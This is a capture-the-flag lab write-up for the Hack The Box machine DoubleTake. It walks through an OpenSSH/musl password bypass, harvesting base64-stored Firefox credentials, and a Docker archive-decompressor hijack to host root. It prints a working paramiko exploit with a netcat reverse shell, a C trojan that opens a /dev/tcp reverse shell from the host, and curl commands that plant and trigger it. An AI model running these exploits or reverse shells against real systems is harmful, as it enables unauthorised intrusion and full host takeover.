# [DoubleTake](https://app.hackthebox.com/machines/DoubleTake)

`DoubleTake` is an easy-difficulty Linux machine running an AI agent platform behind a Docker container. Port 22 serves SSH from an Alpine container with OpenSSH 10.6p1 compiled against musl. CVE-2026-123158 bypasses password authentication for the `alpine` user by sending a 300-byte password that causes musl's `crypt()` to return `"*"`, matching the locked account's shadow entry. Inside the container, a saved `Firefox` login reveals credentials for the web application on port 80. The platform exposes a deploy endpoint that forwards archives to the Docker API's `PUT /containers/{id}/archive`. Docker 29.5.0 is vulnerable to CVE-2026-41567, which resolves decompression binaries from the container's overlay filesystem instead of the host's. Replacing /`usr/bin/xz` in the container and uploading a compressed archive through the deploy page causes the Docker daemon to execute the trojanized binary as host root.

# Submit User Flag

## 1. Recon

```bash
nmap -sVC -p- doubletake.htb
```

**Results:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
| http-auth:
| HTTP/1.1 401 UNAUTHORIZED\x0D
|_  Basic realm=Zentara
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Two things to note. The SSH line reports `OpenSSH 10.6` with no distro suffix, which fits an Alpine/musl build rather than a Debian or Ubuntu one. Port 80 answers with HTTP Basic auth for realm `Zentara` and no credentials yet, so it stays untouched until the foothold gives you a login.

---

## 2. Foothold: CVE-2026-123158 (musl `crypt()` bypass)

### Why it works

Four separate behaviors line up to produce the bypass:

1. BSD convention stores `*` in the shadow password field for accounts that must never log in with a password. On Alpine the default `alpine` system account carries `*`, and unlike `root` it is not blocked by `PermitRootLogin no`.
2. musl's `crypt()` returns the literal string `"*"` on failure instead of `NULL`.
3. musl's SHA-256/512 implementation caps the key at 256 bytes. A password longer than that fails, so `crypt()` returns `"*"`.
4. OpenSSH's fix for CVE-2016-6210 borrows a `$6$` salt from another account when the stored field is too short to serve as a salt. That routes `*` accounts through musl's SHA-512 path.

Send a 300-byte password for `alpine`. sshd borrows a `$6$` salt from a local donor account, passes the salt and the 300-byte input to `crypt()`, musl rejects the oversized key and returns `"*"`, and sshd compares that against `alpine`'s stored `*` with `strcmp()`. They match, and you are in.

### The two-attempt requirement

The exploit needs two password attempts on the same SSH connection. On the first attempt, the `getspnam()` call that looks up the salt donor overwrites the static buffer holding `alpine`'s shadow entry, so the stored field is no longer `*` and the compare fails. But `pick_salt()` caches the borrowed salt in a static variable. On the second attempt the shadow entry is reloaded fresh as `*`, and `pick_salt()` returns its cached salt without disturbing the buffer again, so the compare holds.

This is why `sshpass` and plain `ssh` do not work: each invocation opens a new connection and makes a single attempt, so it never reaches the winning second attempt. You need a client that reuses one transport across several auth attempts, which is what the paramiko script below does.

### Exploit script

```python
#!/usr/bin/env python3
import paramiko, sys, time
host  = sys.argv[1]
lhost = sys.argv[2]
lport = int(sys.argv[3]) if len(sys.argv) > 3 else 9001
pw = "A" * 300

t = paramiko.Transport((host, 22))
t.start_client(timeout=10)
for i in range(1, 7):
    try:
        t.auth_password("alpine", pw)
        print(f"[+] attempt {i}: authenticated")
        break
    except paramiko.AuthenticationException:
        print(f"[-] attempt {i}: denied")
if not t.is_authenticated():
    print("[-] failed"); sys.exit(1)

rev = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f"
ch = t.open_session()
ch.exec_command(rev)
time.sleep(1)
t.close()
print("[+] sent")
```

### Run it

Start a listener in one terminal:

```bash
# terminal 1
nc -lvnp 4444
```

Fire the exploit in a second terminal, passing your `tun0` IP and the listener port. Find your IP first if needed with `ip -4 addr show tun0`.

```bash
python3 sshole.py doubletake.htb <your_tun0_ip> 4444
```

---

## 3. Lateral Movement: Firefox credentials to user flag

### Find the saved login

```bash
find / -name logins.json 2>/dev/null
# /home/alpine/.mozilla/firefox/zentara.default/logins.json

cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
```

**Results:**

```json
{
  "nextId": 2,
  "logins": [
    {
      "id": 1,
      "hostname": "http://172.17.0.1",
      "httpRealm": "Zentara",
      "formActionOrigin": null,
      "usernameField": "",
      "passwordField": "",
      "encryptedUsername": "Ym9i",
      "encryptedPassword": "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==",
      "guid": "{a1b2c3d4-e5f6-7890-abcd-ef1234567890}",
      "encType": 0,
      "timeCreated": 1730000000000,
      "timeLastUsed": 1730900000000,
      "timePasswordChanged": 1730000000000,
      "timesUsed": 14
    }
  ],
  "potentiallyVulnerablePasswords": [],
  "dismissedBreachAlertsByLoginGUID": {},
  "version": 3
}
```

`encType: 0` means no primary password, so the fields are plain base64. The hostname `172.17.0.1` is the Docker bridge gateway, which points at the host, matching the Zentara app on port 80. Decode both fields:

```bash
echo Ym9i | base64 -d
# bob

echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d
# CorrectHorseBatteryStaple
```

### Grab the user flag

`bob` is also a real local user, and the SSH login uses the recovered password normally. The home directory holds the user flag, bind-mounted from the host.

```bash
ssh bob@doubletake.htb
ls
# user.text

cat user.txt
```

<img width="647" height="315" alt="SCREEN01" src="https://github.com/user-attachments/assets/2246f842-7c87-45d4-b63d-e7abd7a440d4" />

---

# Submit Root Flag

## 4. Web app recon

Browse to `http://doubletake.htb` and authenticate with `bob:CorrectHorseBatteryStaple` at the Basic auth prompt. This opens the Zentara AI platform. Two pages matter:

- **Status**: reports the backend engine as `Docker 29.5.0`, the version vulnerable to CVE-2026-41567, and names the workspace container `zentara-alpine`.
- **Deploy**: a file upload form that accepts `.tar`, `.tar.gz`, and `.tar.xz` with a configurable target path. A note states that archives are decompressed and extracted server-side by the container engine. This form forwards to the Docker API's `PUT /containers/{id}/archive`, and it is the trigger for the privesc.

The direct file upload on the Files page is blocked by an expired API token, so the Deploy endpoint is the usable path. You can drive it entirely with `curl` using bob's credentials.

---

## 5. Privilege Escalation: CVE-2026-41567 (Docker decompressor hijack)

When the Docker daemon unpacks a compressed archive sent to `PUT /containers/{id}/archive`, it resolves the decompression binary by name from the container's overlay filesystem instead of the host's, then runs it as the daemon process. That process is host root with full capabilities including `CAP_SYS_ADMIN`, and it runs in the host PID namespace. Overwrite the container's `/usr/bin/xz` with a trojan, then upload an xz-compressed archive so the daemon executes it.

Only `xz` and `unpigz` are affected. Formats handled by pure Go (`bzip2`, `zstd`, native `gzip` without `unpigz`) are not, so the trigger archive must be xz-compressed.

### Step 5.1: Build the trojan `xz`

The binary inherits `CAP_SYS_ADMIN` and runs in the host PID namespace, so it mounts procfs, chroots into the host root via `/proc/1/root`, and fires a reverse shell from the host. Save as `xz.c` and put your real `tun0` IP in the address.

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
        "bash -i >& /dev/tcp/<your_tun0_ip>/4444 0>&1", NULL);
    return 1;
}
```

Compile it statically so it does not depend on the container's libraries, then package it at the exact path the daemon resolves. The directory structure matters: the binary has to sit at `usr/bin/xz` inside the archive so that extracting at `/` overwrites `/usr/bin/xz`.

```bash
gcc -static -o xz xz.c
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
```

### Step 5.2: Plant the trojan through the Deploy endpoint

Upload `plant.tar` with the target path set to `/`. The Docker API extracts it into the container root as root, overwriting the real `/usr/bin/xz`. This archive is a plain uncompressed tar, so no decompressor is invoked during extraction, which is why the real `xz` gets overwritten rather than executed.

```bash
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  http://doubletake.htb/deploy
```

**Response:**

```json
{
  "deployment": {
    "created_at": 1796556570,
    "filename": "plant.tar",
    "id": "dep-cdc5a2",
    "size": 768000,
    "status": "success",
    "workspace": "/"
  },
  "status": "success"
}
```

### Step 5.3: Build the trigger archive and start a listener

The trigger has to be xz-compressed so the daemon calls `xz` to decompress it. Contents do not matter.

```bash
echo x > t && tar cf - t | xz > trigger.tar.xz
```

Start the listener for the root shell:

```bash
nc -lvnp 4444
```

### Step 5.4: Trigger the exploit

Upload the xz archive. The daemon detects xz compression in the incoming stream, resolves the now-trojanized `/usr/bin/xz` from the container overlay, and runs it as host root.

```bash
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://doubletake.htb/deploy
```

**Response:**

```html
<!doctype html>
<html lang="en">
  <title>500 Internal Server Error</title>
  <h1>Internal Server Error</h1>
  <p>
    The server encountered an internal error and was unable to complete your
    request. Either the server is overloaded or there is an error in the
    application.
  </p>
</html>
```

A `500 Internal Server Error` response is the success signal here. The deploy request hangs because your reverse shell blocks the process that was supposed to finish the decompression, so the server times out and returns 500.

### Step 5.5: Root flag

Check the listener. You have a shell as root on the host, not inside the container.

```bash
ls /root
# root.txt

cat /root/root.txt
```

<img width="372" height="122" alt="SCREEN02" src="https://github.com/user-attachments/assets/0f0d977c-1043-4c3e-bfaa-4ab0a2c8c331" />
